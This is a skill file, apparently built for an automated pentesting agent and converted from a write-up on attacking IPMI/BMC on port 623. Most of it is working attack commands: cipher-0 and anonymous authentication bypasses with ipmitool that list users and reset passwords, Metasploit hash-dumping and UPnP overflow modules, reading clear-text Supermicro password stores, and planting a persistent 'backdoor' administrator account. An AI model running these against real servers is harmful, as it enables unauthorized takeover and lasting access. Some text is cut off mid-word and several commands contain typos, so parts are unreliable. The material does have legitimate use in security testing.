---
id: challenge-623-udp-tcp-ipmi-a1b1ec
name: 623/UDP/TCP - IPMI
description: Intelligent Platform Management Interface (IPMI) offers a standardized approach for remote management and monitoring of computer systems, independent of the operating system or power state. This technology allows system administrators to manage systems remotely, even when they're off or unresponsive, and is especially useful for: Pre-OS boot configurations Power-off management Recovery from system failures IPMI is capable of monitoring temperatures, voltages, fan speeds, and power supplies, alongside providing inventory information, reviewing hardware logs, and sending alerts via SNMP. Essenti
category: web
triggers: [623 udp tcp - ipmi, authentication_bypass, unknown, udp, tcp, ipmi]
tools: [nmap, strings]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-126e2a5e9b9e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# 623/UDP/TCP - IPMI

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-126e2a5e9b9e.json` (`TECH-8777895A79FB27BC`)
**Source validation:** `imported`

## When to use

- 623/UDP/TCP - IPMI
- authentication_bypass
- Unknown

## Steps

### 1. Discovery

You can identify the version using:

```bash
nmap -n -p 623 10.0.0./24
nmap -n-sU -p 623 10.0.0./24
use  auxiliary/scanner/ipmi/ipmi_version
```

### 2. Discovery (command 2)

You can identify the version using:

```bash
use auxiliary/scanner/ipmi/ipmi_version
nmap -sU --script ipmi-version -p 623 {target_ip}
```

### 3. **IPMI Authentication Bypass via Cipher 0**

To detect this flaw, the following Metasploit auxiliary scanner can be employed: Exploitation of this flaw is achievable with ipmitool, as demonstrated below, allowing for the listing and modification of user passwords:

```bash
use auxiliary/scanner/ipmi/ipmi_cipher_zero
```

### 4. **IPMI Authentication Bypass via Cipher 0** (command 2)

To detect this flaw, the following Metasploit auxiliary scanner can be employed: Exploitation of this flaw is achievable with ipmitool, as demonstrated below, allowing for the listing and modification of user passwords:

```bash
apt-get install ipmitool # Installation command
ipmitool -I lanplus -C 0 -H {target_ip} -U root -P root user list # Lists users
ipmitool -I lanplus -C 0 -H {target_ip} -U root -P root user set password 2 abc123 # Changes password
```

### 5. **IPMI 2.0 RAKP Authentication Remote Password Hash Retrieval**

This vulnerability enables retrieval of salted hashed passwords (MD5 and SHA1) for any existing username. To test this vulnerability, Metasploit offers a module:

```bash
msf > use auxiliary/scanner/ipmi/ipmi_dumphashes
```

### 6. **IPMI Anonymous Authentication**

A default configuration in many BMCs allows "anonymous" access, characterized by null username and password strings. This configuration can be exploited to reset passwords of named user accounts using ipmitool:

```bash
ipmitool -I lanplus -H {target_ip} -U '' -P '' user list
ipmitool -I lanplus -H {target_ip} -U '' -P '' user set password 2 newpassword
```

### 7. **Supermicro IPMI Clear-text Passwords**

A critical design choice in IPMI 2.0 necessitates the storage of clear-text passwords within BMCs for authentication purposes. Supermicro's storage of these passwords in locations such as /nv/PSBlock or /nv/PSStore raises significant security concerns:

```bash
cat /nv/PSBlock
```

### 8. **Supermicro IPMI UPnP Vulnerability**

Supermicro's inclusion of a UPnP SSDP listener in its IPMI firmware, particularly on UDP port 1900, introduces a severe security risk. Vulnerabilities in the Intel SDK for UPnP Devices version 1.3.1, as detailed by Rapid7's disclosure, allow for root access to the BMC:

```bash
msf> use exploit/multi/upnp/libupnp_ssdp_overflow
```

### 9. Introducing Backdoors into BMC from the Host

Upon compromising a host equipped with a BMC, the local BMC interface can be leveraged to insert a backdoor user account, creating a lasting presence on the server. This attack necessitates the presence of ipmitool on the compromised host and the activation of BMC driver support. The following commands illustrate how a new user account can be injected into the BMC using the host's local interface, which bypasses the need for authentication. This technique is applicable to a wide range of operati

```bash
ipmitool user list
ID  Name        Callin  Link Auth    IPMI Msg  Channel Priv Limit
2  ADMIN            true    false      false      Unknown (0x00)
3  root            true    false      false      Unknown (0x00)

ipmitool user set name 4 backdoor
ipmitool user set password 4 backdoor
ipmitool user priv 4 4
ipmitool user list
ID  Name        Callin  Link Auth    IPMI Msg  Channel Priv Limit
2  ADMIN            true    false      false      Unknown (0x00)
3  root            true    false      false      Unknown (0x00)
4  backdoor        true    false      true      ADMINISTRATOR
```

## Placeholders to review

`IPMI`, `ADMIN`, `ADMINISTRATOR`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
